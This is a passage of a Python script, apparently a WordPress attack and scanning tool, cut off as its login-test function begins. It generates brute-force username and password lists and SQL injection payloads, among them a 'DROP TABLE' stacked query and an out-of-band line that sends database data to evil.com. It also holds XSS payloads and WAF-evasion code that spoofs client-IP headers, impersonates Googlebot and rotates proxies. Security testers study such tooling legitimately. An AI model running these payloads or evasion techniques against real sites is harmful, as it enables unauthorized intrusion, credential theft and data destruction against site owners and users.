#!/usr/bin/env python3
"""
WordPress Ultimate Security Tester v5.0
Advanced Security Scanner with Bypass Techniques
Created for comprehensive WordPress penetration testing
"""

import requests
import urllib.parse
import re
import os
import sys
import json
import time
import threading
import random
import hashlib
import base64
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
import colorama
from colorama import Fore, Style, Back
import dns.resolver
import socket
import ssl
import ipaddress
import uuid
import html
import itertools

# Initialize colorama
colorama.init(autoreset=True)

class WordPressSecurityTester:
    def __init__(self, base_url, proxies=None, user_agent=None, delay=0.5, timeout=15):
        """
        Initialize WordPress Security Tester
        
        Args:
            base_url (str): Target WordPress site URL
            proxies (dict): Proxy configuration
            user_agent (str): Custom User-Agent
            delay (float): Delay between requests
            timeout (int): Request timeout
        """
        self.base_url = base_url.rstrip('/')
        self.proxies = proxies
        self.user_agent = user_agent or self.get_advanced_user_agent()
        self.delay = delay
        self.timeout = timeout
        self.session = requests.Session()
        self.lock = threading.Lock()
        
        # Suppress SSL warnings
        requests.packages.urllib3.disable_warnings()
        
        # WordPress paths
        self.wp_paths = {
            'login': '/wp-login.php',
            'admin': '/wp-admin/',
            'admin_post': '/wp-admin/admin-post.php',
            'admin_ajax': '/wp-admin/admin-ajax.php',
            'xmlrpc': '/xmlrpc.php',
            'rest_api': '/wp-json/wp/v2/',
            'rest_api_users': '/wp-json/wp/v2/users',
            'install': '/wp-admin/install.php',
            'upgrade': '/wp-admin/upgrade.php',
            'signup': '/wp-signup.php',
            'wp_cron': '/wp-cron.php',
            'trackback': '/wp-trackback.php',
            'load_scripts': '/wp-admin/load-scripts.php',
            'load_styles': '/wp-admin/load-styles.php',
            'config': '/wp-config.php',
            'admin_upgrade': '/wp-admin/upgrade.php?step=1'
        }
        
        # Results storage
        self.results = {
            "scan_info": {
                "target": self.base_url,
                "start_time": "",
                "end_time": "",
                "duration": 0
            },
            "wordpress_info": {
                "detected": False,
                "version": "",
                "plugins": [],
                "themes": [],
                "users": [],
                "valid_usernames": []
            },
            "security_tests": {
                "authentication_tests": [],
                "authorization_tests": [],
                "injection_tests": [],
                "information_disclosure": [],
                "misconfiguration_tests": [],
                "vulnerability_checks": []
            },
            "brute_force_results": {
                "attempts": 0,
                "successful_logins": [],
                "failed_logins": 0,
                "rate_limiting": False,
                "valid_usernames_found": [],
                "tested_combinations": []
            },
            "security_score": 0,
            "recommendations": [],
            "critical_issues": []
        }
        
        # Test counters
        self.stats = {
            "total_tests": 0,
            "passed": 0,
            "failed": 0,
            "warnings": 0,
            "critical": 0
        }
        
        # Wordlists
        self.username_list = []
        self.password_list = []
        self.proxy_list = []
        self.current_proxy_index = 0
        
        # Valid usernames found during testing
        self.valid_usernames = []
        
        # Advanced bypass techniques
        self.bypass_techniques = {
            'waf': [
                'Unicode Encoding',
                'Double Encoding',
                'Case Variation',
                'Null Byte Injection',
                'Overlong UTF-8',
                'HTML Entities',
                'Hex Encoding',
                'Octal Encoding'
            ],
            'sqli': [
                'Union Select Bypass',
                'Error Based Bypass',
                'Time Based Bypass',
                'Boolean Based Bypass',
                'Stacked Queries',
                'Out-of-Band'
            ],
            'xss': [
                'Event Handler Bypass',
                'JavaScript URI Bypass',
                'SVG XSS Bypass',
                'HTML5 Entity Bypass',
                'Unicode Bypass',
                'Template Injection'
            ]
        }
        
        # Output directories
        self.base_dir = os.path.dirname(os.path.abspath(__file__))
        self.output_dir = os.path.join(self.base_dir, "wp_security_results")
        self.reports_dir = os.path.join(self.output_dir, "reports")
        self.wordlists_dir = os.path.join(self.output_dir, "wordlists")
        self.logs_dir = os.path.join(self.output_dir, "logs")
        self.found_dir = os.path.join(self.output_dir, "found_data")
        
        # Create directories
        for directory in [self.output_dir, self.reports_dir, self.wordlists_dir, self.logs_dir, self.found_dir]:
            os.makedirs(directory, exist_ok=True)
        
        # Create default wordlists if not exist
        self.create_advanced_wordlists()
        
        # Session configuration with advanced headers
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9,fa;q=0.8',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'DNT': '1'
        })
        
        if self.proxies:
            self.session.proxies.update(self.proxies)
        
        # Rate limiting protection
        self.request_count = 0
        self.last_request_time = time.time()
        
        # Cookie jar for persistence
        self.cookies_file = os.path.join(self.found_dir, "cookies.json")
        
        print(f"{Fore.CYAN}[*] WordPress Ultimate Security Tester v5.0 initialized{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] Target: {self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[+] User Agent: {self.user_agent[:50]}...{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[+] Output Directory: {self.output_dir}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[+] Advanced Bypass Techniques: {len(self.bypass_techniques['waf'])} WAF bypass methods{Style.RESET_ALL}")
    
    def get_advanced_user_agent(self):
        """Get advanced User-Agent with rotation capability"""
        user_agents = [
            # Chrome on Windows
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.159 Safari/537.36',
            
            # Firefox on Windows
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0',
            
            # Safari on Mac
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            
            # Chrome on Linux
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            
            # Mobile browsers
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
            'Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36',
            
            # Edge browser
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
            
            # SEO bots (sometimes allowed)
            'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
            'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)'
        ]
        return random.choice(user_agents)
    
    def create_advanced_wordlists(self):
        """Create advanced wordlists for testing"""
        # Advanced username list
        advanced_usernames = [
            # Default WordPress usernames
            'admin', 'administrator', 'wordpress', 'wpadmin', 
            'user', 'test', 'demo', 'owner',
            
            # Common variations
            'admin1', 'admin2', 'admin3', 'admin123',
            'administrator1', 'administrator123',
            'wpadmin1', 'wpadmin123',
            
            # Role-based usernames
            'editor', 'author', 'contributor', 'subscriber',
            'superadmin', 'superuser', 'root', 'sysadmin',
            'webmaster', 'webadmin', 'siteadmin', 'blogadmin',
            
            # Language variations
            'مدیر', 'админ', '管理者', '관리자',
            
            # Common patterns
            'user1', 'user2', 'user3', 'user123',
            'test1', 'test2', 'test3', 'test123',
            'demo1', 'demo2', 'demo3',
            
            # Company/Organization patterns
            'company', 'companyadmin', 'orgadmin',
            'web', 'webadmin', 'site', 'siteadmin',
            
            # Email patterns
            'admin@example.com', 'administrator@example.com',
            'webmaster@example.com', 'info@example.com',
            
            # Special characters
            'admin-user', 'admin.user', 'admin_user',
            'admin@123', 'admin#123', 'admin$123'
        ]
        
        username_file = os.path.join(self.wordlists_dir, "advanced_usernames.txt")
        if not os.path.exists(username_file):
            with open(username_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(advanced_usernames))
        
        # Advanced password list
        advanced_passwords = [
            # Most common passwords
            'admin', 'password', '123456', '12345678', '123456789',
            'admin123', 'password123', '1234567890',
            
            # Wordpress specific
            'wordpress', 'WordPress', 'wordpress123', 'WordPress123',
            'wpadmin', 'wpadmin123', 'wppassword',
            
            # Year based
            '2024', '2023', '2022', '2021', '2020',
            '2024!', '2023!', '2022!',
            
            # Season based
            'spring2024', 'summer2024', 'autumn2024', 'winter2024',
            
            # Common patterns
            'qwerty', 'qwerty123', 'qwertyuiop',
            'asdfgh', 'asdfgh123', 'asdfghjkl',
            'zxcvbn', 'zxcvbn123', 'zxcvbnm',
            
            # Name based
            'letmein', 'welcome', 'monkey', 'dragon',
            'baseball', 'football', 'sunshine', 'master',
            'hello', 'trustno1', 'superman',
            
            # Keyboard patterns
            '1qaz2wsx', '1q2w3e4r', '1q2w3e4r5t',
            '!qaz2wsx', '!qaz@wsx', 'zaq12wsx',
            
            # Company based
            'company123', 'org123', 'business123',
            'office123', 'work123',
            
            # Advanced patterns
            'P@ssw0rd', 'P@ssword123', 'Passw0rd!',
            'Admin@123', 'Admin#2024', 'Admin$123',
            'Wordpress@123', 'Wp@2024', 'Site@123',
            
            # Special character patterns
            '123!@#', '123@#$', '123#$%',
            '!@#$%^', '!@#$%^&', '!@#$%^&*',
            
            # Number sequences
            '111111', '222222', '333333', '444444',
            '555555', '666666', '777777', '888888',
            '999999', '000000',
            
            # Repeated patterns
            'aaaaaa', 'bbbbbb', 'cccccc', 'dddddd',
            'abcdef', 'abc123', 'abc@123',
            
            # Short but common
            'pass', 'pass1', 'pass123',
            'admin1', 'admin12', 'admin1234'
        ]
        
        password_file = os.path.join(self.wordlists_dir, "advanced_passwords.txt")
        if not os.path.exists(password_file):
            with open(password_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(advanced_passwords))
        
        # Admin paths for directory brute force
        admin_paths = [
            # WordPress default
            '/wp-admin/', '/wp-login.php', '/wp-admin/admin.php',
            '/wp-admin/index.php', '/wp-admin/install.php',
            
            # Common alternatives
            '/admin/', '/administrator/', '/login/', '/dashboard/',
            '/controlpanel/', '/adminpanel/', '/cp/', '/panel/',
            '/backend/', '/user/', '/account/', '/signin/', '/member/',
            
            # Language variations
            '/administracion/', '/administration/', '/verwalten/',
            '/beheer/', '/hallinta/', '/gestao/', '/gestione/',
            
            # Subdirectories
            '/admin/index.php', '/admin/login.php', '/admin/admin.php',
            '/administrator/index.php', '/administrator/login.php',
            '/user/login.php', '/user/admin.php',
            
            # Common files
            '/admin_area/', '/admin1/', '/admin2/', '/admin3/',
            '/admin4/', '/admin5/', '/usuarios/', '/usuario/',
            
            # Backup files
            '/admin.bak', '/admin.php.bak', '/admin.php.save',
            '/admin.php.old', '/admin.php.backup',
            
            # Configuration files
            '/admin/config.php', '/admin/settings.php',
            '/admin/configuration.php'
        ]
        
        paths_file = os.path.join(self.wordlists_dir, "admin_paths.txt")
        if not os.path.exists(paths_file):
            with open(paths_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(admin_paths))
        
        # SQL injection payloads
        sqli_payloads = [
            # Basic SQLi
            "'", '"', "`",
            "'--", '"--', "`--",
            "' OR '1'='1", '" OR "1"="1',
            "' OR 1=1--", '" OR 1=1--',
            "' OR 1=1#", '" OR 1=1#',
            
            # Union based
            "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
            "' UNION SELECT 1,2,3--", "' UNION SELECT @@version--",
            
            # Error based
            "' AND ExtractValue(1,CONCAT(0x7e,version()))--",
            "' AND UpdateXML(1,CONCAT(0x7e,version()),1)--",
            
            # Time based
            "' AND SLEEP(5)--", "' OR SLEEP(5)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            
            # Blind boolean
            "' AND 1=1--", "' AND 1=2--",
            "' AND SUBSTRING(@@version,1,1)='5'--",
            
            # WAF bypass
            "'/*!50000OR*/'1'='1", "'/**/OR/**/'1'='1",
            "'%0AOR%0A'1'='1", "'%09OR%09'1'='1",
            "'%0DOR%0D'1'='1", "'%20OR%20'1'='1",
            
            # Double encoding
            "%27%20OR%20%271%27%3D%271",
            "%2527%2520OR%2520%25271%2527%253D%25271",
            
            # Unicode
            "%u0027%u0020OR%u0020%u00271%u0027%u003D%u00271",
            
            # MySQL comments
            "'/*!50000OR*/'1'='1'/*",
            "'/**/OR/**/'1'='1'/**/--",
            
            # Advanced bypass
            "'\nor\n'1'='1", "'\tOR\t'1'='1",
            "'\rOR\r'1'='1", "' OR\n'1'='1",
            "'\nAND\n'1'='1", "'\tAND\t'1'='1",
            
            # Stacked queries (if supported)
            "'; DROP TABLE users--", "'; SELECT * FROM users--",
            
            # Out-of-band
            "'||UTL_HTTP.request('http://evil.com/'||(SELECT user FROM dual))--",
        ]
        
        sqli_file = os.path.join(self.wordlists_dir, "sqli_payloads.txt")
        if not os.path.exists(sqli_file):
            with open(sqli_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(sqli_payloads))
        
        # XSS payloads
        xss_payloads = [
            # Basic XSS
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg/onload=alert("XSS")>',
            '<body onload=alert("XSS")>',
            '<iframe src="javascript:alert(`XSS`)">',
            
            # Event handlers
            '<img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '<body onload=alert(1)>',
            '<input onfocus=alert(1) autofocus>',
            '<marquee onstart=alert(1)>',
            
            # JavaScript URI
            'javascript:alert(1)',
            'javascript:alert(document.domain)',
            'JaVaScRiPt:alert(1)',
            'javascript://evil.com',
            
            # Data URI
            'data:text/html,<script>alert(1)</script>',
            'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
            
            # SVG payloads
            '<svg><script>alert(1)</script></svg>',
            '<svg><g onload="alert(1)"></g></svg>',
            '<svg><script>alert&#40;1&#41</script></svg>',
            
            # Bypass techniques
            '<scr<script>ipt>alert(1)</scr</script>ipt>',
            '<<script>script>alert(1)</script>',
            '<img src="x" onerror="alert`1`">',
            
            # HTML5 entities
            '&lt;script&gt;alert(1)&lt;/script&gt;',
            '%3Cscript%3Ealert(1)%3C/script%3E',
            
            # Unicode bypass
            '\u003Cscript\u003Ealert(1)\u003C/script\u003E',
            '\u003Cimg src=x onerror=alert(1)\u003E',
            
            # No script tags
            '<img src=1 href=1 onerror="javascript:alert(1)">',
            '<audio src=1 onerror=alert(1)>',
            '<video src=1 onerror=alert(1)>',
            '<object data="javascript:alert(1)">',
            
            # Template injection
            '${alert(1)}',
            '{{alert(1)}}',
            '#{alert(1)}',
            '<%= alert(1) %>',
            
            # CSS injection
            '<style>@import "javascript:alert(1)";</style>',
            '<div style="background:url(javascript:alert(1))">',
            
            # Iframe
            '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
            '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>',
            
            # Form
            '<form><button formaction="javascript:alert(1)">X</button></form>',
            '<isindex action="javascript:alert(1)" type=image>',
            
            # Meta tag
            '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
            
            # Link tag
            '<link rel=import href="javascript:alert(1)">',
            
            # MathML
            '<math><mi//xlink:href="javascript:alert(1)">CLICK</mi></math>',
            
            # Details tag
            '<details open ontoggle=alert(1)>',
            
            # Embed tag
            '<embed src="javascript:alert(1)">',
            
            # Object tag
            '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
        ]
        
        xss_file = os.path.join(self.wordlists_dir, "xss_payloads.txt")
        if not os.path.exists(xss_file):
            with open(xss_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(xss_payloads))
    
    def print_banner(self):
        """Display tool banner"""
        banner = f"""
{Fore.CYAN}{'='*80}
╔╦╗┬ ┬┌─┐┬─┐┌─┐┌─┐┬ ┬  ╦ ╦┌─┐┬─┐┌─┐┌┬┐┌─┐  ╔═╗┌─┐┌┬┐┌─┐┬─┐┌┬┐┌─┐┬─┐
 ║ ├─┤├─┤├┬┘│  ├─┤└┬┘  ║ ║├─┤├┬┘├─┤ │ ├┤ ├┬┘  ╚═╗│  ├┬┘├─┤│   │ ││ ││││
 ╩ ┴ ┴┴ ┴┴└─└─┘┴ ┴ ┴   ╚═╝┴ ┴┴└─┴ ┴ ┴ └─┘┴└─  ╚═╝└─┘┴└─┴ ┴└─┘ ┴ ┴└─┘┘└┘
{'='*80}
{Fore.YELLOW}WordPress Ultimate Security Tester v5.0 | Advanced Penetration Testing Tool
{Fore.GREEN}Enhanced with Advanced Bypass Techniques and Comprehensive Testing
{Fore.CYAN}Created for Authorized Security Testing Only
{'='*80}{Style.RESET_ALL}
        """
        print(banner)
    
    def print_test_header(self, test_name, description=""):
        """Print test header with styling"""
        print(f"\n{Fore.CYAN}{'━'*80}")
        print(f"🔍 {Fore.WHITE}{test_name}")
        if description:
            print(f"{Fore.YELLOW}   {description}")
        print(f"{Fore.CYAN}{'━'*80}{Style.RESET_ALL}")
    
    def print_result(self, level, message, url="", details=""):
        """
        Print test result with color coding
        
        Args:
            level (str): SUCCESS, WARNING, FAILED, CRITICAL, INFO
            message (str): Result message
            url (str): Test URL
            details (str): Additional details
        """
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        colors = {
            "SUCCESS": Fore.GREEN,
            "WARNING": Fore.YELLOW,
            "FAILED": Fore.RED,
            "CRITICAL": Fore.RED + Style.BRIGHT,
            "INFO": Fore.BLUE
        }
        
        symbols = {
            "SUCCESS": "✅",
            "WARNING": "⚠️",
            "FAILED": "❌",
            "CRITICAL": "🔥",
            "INFO": "ℹ️"
        }
        
        color = colors.get(level, Fore.WHITE)
        symbol = symbols.get(level, "•")
        
        # Update statistics
        with self.lock:
            self.stats["total_tests"] += 1
            if level == "SUCCESS":
                self.stats["passed"] += 1
            elif level == "WARNING":
                self.stats["warnings"] += 1
            elif level == "FAILED":
                self.stats["failed"] += 1
            elif level == "CRITICAL":
                self.stats["critical"] += 1
        
        # Format output
        result_line = f"{Fore.WHITE}[{timestamp}] {color}{symbol} {message}{Style.RESET_ALL}"
        
        if url:
            result_line += f"\n   {Fore.CYAN}📎 URL: {url}{Style.RESET_ALL}"
        
        if details:
            result_line += f"\n   {Fore.WHITE}📝 {details}{Style.RESET_ALL}"
        
        print(result_line)
        
        # Log to file
        self.log_to_file(level, message, url, details)
    
    def log_to_file(self, level, message, url="", details=""):
        """Log result to file"""
        log_file = os.path.join(self.logs_dir, f"scan_{datetime.now().strftime('%Y%m%d')}.log")
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        with open(log_file, 'a', encoding='utf-8') as f:
            log_entry = f"[{timestamp}] [{level}] {message}"
            if url:
                log_entry += f" | URL: {url}"
            if details:
                log_entry += f" | Details: {details}"
            f.write(log_entry + "\n")
    
    def advanced_request(self, url, method="GET", data=None, params=None, headers=None, 
                        cookies=None, allow_redirects=False, timeout=None, 
                        bypass_waf=False, retry_count=3):
        """
        Advanced HTTP request with WAF bypass, retry logic, and intelligent handling
        
        Args:
            url (str): Target URL
            method (str): HTTP method
            data (dict): POST data
            params (dict): URL parameters
            headers (dict): Custom headers
            cookies (dict): Cookies
            allow_redirects (bool): Follow redirects
            timeout (int): Request timeout
            bypass_waf (bool): Use WAF bypass techniques
            retry_count (int): Number of retry attempts
            
        Returns:
            Response object or None
        """
        # Rate limiting with jitter
        current_time = time.time()
        time_since_last = current_time - self.last_request_time
        
        if time_since_last < self.delay:
            sleep_time = self.delay - time_since_last + random.uniform(0, 0.1)  # Add jitter
            time.sleep(sleep_time)
        
        self.last_request_time = time.time()
        self.request_count += 1
        
        # Prepare request with advanced headers
        req_headers = self.session.headers.copy()
        
        # Add custom headers if provided
        if headers:
            req_headers.update(headers)
        
        # Advanced WAF bypass techniques
        if bypass_waf:
            # Randomize User-Agent
            req_headers['User-Agent'] = self.get_advanced_user_agent()
            
            # Add WAF bypass headers
            bypass_headers = {
                'X-Forwarded-For': f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Real-IP': f'192.168.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Client-IP': f'10.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'CF-Connecting-IP': f'172.16.{random.randint(1,255)}.{random.randint(1,255)}',
                'True-Client-IP': f'169.254.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Originating-IP': f'198.{random.randint(1,255)}.{random.randint(1,255)}.1',
                'X-Remote-IP': f'203.0.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Remote-Addr': f'100.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}',
                'X-Host': urllib.parse.urlparse(url).hostname,
                'X-Forwarded-Host': urllib.parse.urlparse(url).hostname,
                
                # Cache control variations
                'Cache-Control': random.choice([
                    'no-cache', 'max-age=0', 'no-store', 'must-revalidate',
                    'private', 'public', 'no-transform'
                ]),
                
                # Accept variations
                'Accept': random.choice([
                    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    '*/*',
                    'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
                ]),
                
                # Accept-Language variations
                'Accept-Language': random.choice([
                    'en-US,en;q=0.9',
                    'en-US,en;q=0.8',
                    'en-GB,en;q=0.9',
                    'en;q=0.8',
                    'fa-IR,fa;q=0.9,en;q=0.8',
                    'de-DE,de;q=0.9,en;q=0.8'
                ]),
                
                # Connection variations
                'Connection': random.choice(['keep-alive', 'close', 'upgrade']),
                
                # Upgrade-Insecure-Requests variations
                'Upgrade-Insecure-Requests': random.choice(['1', '0']),
                
                # DNT header
                'DNT': random.choice(['1', '0']),
                
                # Sec-Fetch headers
                'Sec-Fetch-Dest': 'document',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-Site': 'none',
                'Sec-Fetch-User': '?1',
                
                # Viewport width for mobile detection bypass
                'Viewport-Width': str(random.randint(320, 1920)),
                
                # Device memory
                'Device-Memory': str(random.choice([0.25, 0.5, 1, 2, 4, 8])),
                
                # RTT
                'RTT': str(random.randint(50, 500)),
                
                # Downlink
                'Downlink': str(random.uniform(0.5, 10.0)),
                
                # ECT
                'ECT': random.choice(['4g', '3g', '2g', 'slow-2g'])
            }
            
            req_headers.update(bypass_headers)
        
        if timeout is None:
            timeout = self.timeout
        
        # Retry logic
        for attempt in range(retry_count):
            try:
                # Rotate proxy if available
                if self.proxy_list and attempt > 0:
                    self.session.proxies.update(self.rotate_proxy())
                
                if method.upper() == "POST":
                    response = self.session.post(
                        url,
                        data=data,
                        params=params,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                elif method.upper() == "PUT":
                    response = self.session.put(
                        url,
                        data=data,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                elif method.upper() == "DELETE":
                    response = self.session.delete(
                        url,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                else:
                    response = self.session.get(
                        url,
                        params=params,
                        headers=req_headers,
                        cookies=cookies,
                        allow_redirects=allow_redirects,
                        timeout=timeout,
                        verify=False,
                        proxies=self.proxies
                    )
                
                # Check for Cloudflare/WAF challenges
                if response.status_code == 403:
                    if 'cloudflare' in response.text.lower() or 'waf' in response.text.lower():
                        self.print_result("WARNING", f"WAF/Cloudflare detected (attempt {attempt + 1})", url)
                        if attempt < retry_count - 1:
                            time.sleep(2)  # Wait before retry
                            continue
                
                # Check for rate limiting
                if response.status_code == 429:
                    self.print_result("WARNING", f"Rate limited (attempt {attempt + 1})", url)
                    if attempt < retry_count - 1:
                        wait_time = (attempt + 1) * 5  # Exponential backoff
                        time.sleep(wait_time)
                        continue
                
                return response
                
            except requests.exceptions.Timeout:
                if attempt < retry_count - 1:
                    self.print_result("WARNING", f"Request timeout, retrying... (attempt {attempt + 1})", url)
                    time.sleep(1)
                    continue
                else:
                    self.print_result("WARNING", f"Request timeout after {retry_count} attempts", url)
                    return None
                    
            except requests.exceptions.ConnectionError:
                if attempt < retry_count - 1:
                    self.print_result("WARNING", f"Connection error, retrying... (attempt {attempt + 1})", url)
                    time.sleep(2)
                    continue
                else:
                    self.print_result("WARNING", f"Connection error after {retry_count} attempts", url)
                    return None
                    
            except requests.exceptions.TooManyRedirects:
                self.print_result("WARNING", "Too many redirects", url)
                return None
                
            except Exception as e:
                if attempt < retry_count - 1:
                    self.print_result("WARNING", f"Request error: {str(e)[:50]}, retrying...", url)
                    time.sleep(1)
                    continue
                else:
                    self.print_result("WARNING", f"Request error after {retry_count} attempts: {str(e)[:50]}", url)
                    return None
        
        return None
    
    def detect_wordpress(self):
        """Advanced WordPress detection with multiple techniques"""
        self.print_test_header("WordPress Detection", "Advanced WordPress detection with multiple techniques")
        
        wp_indicators = [
            # HTML indicators
            ('/wp-content/', 'wp-content directory'),
            ('/wp-includes/', 'wp-includes directory'),
            ('wp-json', 'REST API endpoint'),
            ('wp-admin', 'Admin interface'),
            ('WordPress', 'WordPress generator tag'),
            ('wp-embed.min.js', 'WordPress embed script'),
            ('wp-emoji-release.min.js', 'WordPress emoji script'),
            ('xmlrpc.php', 'XML-RPC endpoint'),
            
            # Meta tags
            ('<meta name="generator" content="WordPress', 'WordPress generator meta'),
            ('content="WordPress"', 'WordPress content'),
            
            # Link tags
            ('wp-content/themes/', 'Themes directory'),
            ('wp-content/plugins/', 'Plugins directory'),
            
            # Scripts
            ('wp-includes/js/', 'WordPress JavaScript'),
            ('wp-admin/js/', 'Admin JavaScript'),
            
            # Classes
            ('wp-admin-bar', 'Admin bar class'),
            ('admin-bar', 'Admin bar'),
            ('wp-core-ui', 'WordPress core UI'),
        ]
        
        response = self.advanced_request(self.base_url, bypass_waf=True)
        wp_detected = False
        detection_details = []
        
        if response:
            content = response.text.lower()
            
            for indicator, description in wp_indicators:
                if indicator.lower() in content:
                    detection_details.append(description)
                    wp_detected = True
            
            # Check WordPress version with multiple techniques
            version = self.extract_wordpress_version_advanced(response.text)
            if version:
                self.results["wordpress_info"]["version"] = version
                self.print_result("INFO", f"WordPress version detected: {version}", 
                                self.base_url, "Version extracted from HTML")
        
        # Check common WordPress files
        wp_files_to_check = [
            '/wp-login.php',
            '/readme.html',
            '/license.txt',
            '/wp-signup.php',
            '/wp-cron.php',
            '/wp-trackback.php',
            '/wp-links-opml.php',
            '/wp-load.php',
            '/wp-config-sample.php',
            '/wp-mail.php'
        ]
        
        for wp_file in wp_files_to_check:
            file_url = self.base_url + wp_file
            file_response = self.advanced_request(file_url, bypass_waf=True)
            
            if file_response:
                if file_response.status_code == 200:
                    self.print_result("SUCCESS", f"WordPress file found: {wp_file}", file_url)
                    wp_detected = True
                    detection_details.append(f"File: {wp_file}")
                
                # Check for specific headers
                if 'server' in file_response.headers:
                    server = file_response.headers['server']
                    if 'wordpress' in server.lower() or 'wp' in server.lower():
                        self.print_result("INFO", f"WordPress server header: {server}", file_url)
                        wp_detected = True
        
        # Check for WordPress APIs
        api_endpoints = [
            '/wp-json/',
            '/xmlrpc.php',
            '/wp-admin/admin-ajax.php'
        ]
        
        for api_endpoint in api_endpoints:
            api_url = self.base_url + api_endpoint
            api_response = self.advanced_request(api_url, bypass_waf=True)
            
            if api_response and api_response.status_code == 200:
                if 'wordpress' in api_response.text.lower() or 'wp' in api_response.text.lower():
                    self.print_result("SUCCESS", f"WordPress API endpoint: {api_endpoint}", api_url)
                    wp_detected = True
                    detection_details.append(f"API: {api_endpoint}")
        
        if wp_detected:
            self.results["wordpress_info"]["detected"] = True
            self.print_result("SUCCESS", "WordPress successfully detected", self.base_url,
                            f"Indicators found: {', '.join(detection_details[:5])}")
            return True
        else:
            self.print_result("WARNING", "WordPress not detected or indicators hidden", 
                            self.base_url, "Site may be using security through obscurity")
            return False
    
    def extract_wordpress_version_advanced(self, html):
        """Extract WordPress version using multiple techniques"""
        patterns = [
            # Meta generator tag (most common)
            r'<meta name="generator" content="WordPress (\d+\.\d+(?:\.\d+)?)"',
            r'content="WordPress (\d+\.\d+(?:\.\d+)?)"',
            
            # Readme file version
            r'Version (\d+\.\d+(?:\.\d+)?)',
            
            # Script versions
            r'wp-embed\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/js/wp-embed\.min\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'ver=(\d+\.\d+(?:\.\d+)?)',
            
            # CSS versions
            r'wp-includes/css/.*?ver=(\d+\.\d+(?:\.\d+)?)',
            
            # Admin page version
            r'WordPress (\d+\.\d+(?:\.\d+)?)',
            
            # RSS feed version
            r'<generator>https://wordpress.org/\?v=(\d+\.\d+(?:\.\d+)?)</generator>',
            
            # Sitemap version
            r'generated-by="WordPress/(\d+\.\d+(?:\.\d+)?)"',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                version = match.group(1)
                # Validate version format
                if re.match(r'^\d+\.\d+(?:\.\d+)?$', version):
                    return version
        
        return None
    
    def test_login_page_security(self):
